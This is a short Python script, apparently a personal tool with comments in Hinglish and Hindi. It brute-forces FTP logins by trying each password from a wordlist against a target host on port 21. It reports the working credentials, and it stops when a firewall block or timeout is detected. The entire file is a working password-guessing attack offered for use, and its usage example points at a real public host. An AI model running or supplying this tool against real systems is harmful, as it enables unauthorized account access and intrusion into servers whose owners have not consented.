import ftplib
import sys

if len(sys.argv) != 4:
    print("Upyog: python3 ftp_bruteforce_tool.py <Target_IP> <Username> <Password_File>")
    print("Example: python3 ftp_bruteforce_tool.py httpbin.org anonymous passwords.txt")
    sys.exit(1)

target = sys.argv[1]
username_to_test = sys.argv[2]
password_file = sys.argv[3]
port = 21

print(f"\n--- Brute Force Attack on {target}:{port} ---")
print(f"Checking User: {username_to_test} using {password_file}")

try:
    with open(password_file, 'r') as file:
        for line in file:
            password = line.strip() 
            
            try:
                ftp = ftplib.FTP()
                ftp.connect(target, port, timeout=3) # Timeout kam kiya
                
                ftp.login(user=username_to_test, passwd=password)
                
                print(f"\n[!!! SUCCESS !!!] Found Password!")
                print(f"-> {username_to_test}:{password}")
                ftp.quit()
                sys.exit(0) # Safal hone par pura program rok do
                
            except ftplib.error_perm:
                print(f"[-] Failed: {username_to_test}:{password}")
                
            except Exception as e:
                # Connection error (Firewall block) ya timeout
                print(f"\n[ERROR] Connection problem (Firewall block/Timeout). Attack stopped.")
                sys.exit(1)

except FileNotFoundError:
    print(f"\n[ERROR] File {password_file} not found. Ensure it is in the same folder.")
except Exception as e:
    print(f"\n[FATAL ERROR] {e}")

# चलाने का तरीका: python3 ftp_bruteforce_tool.py httpbin.org anonymous passwords.txt

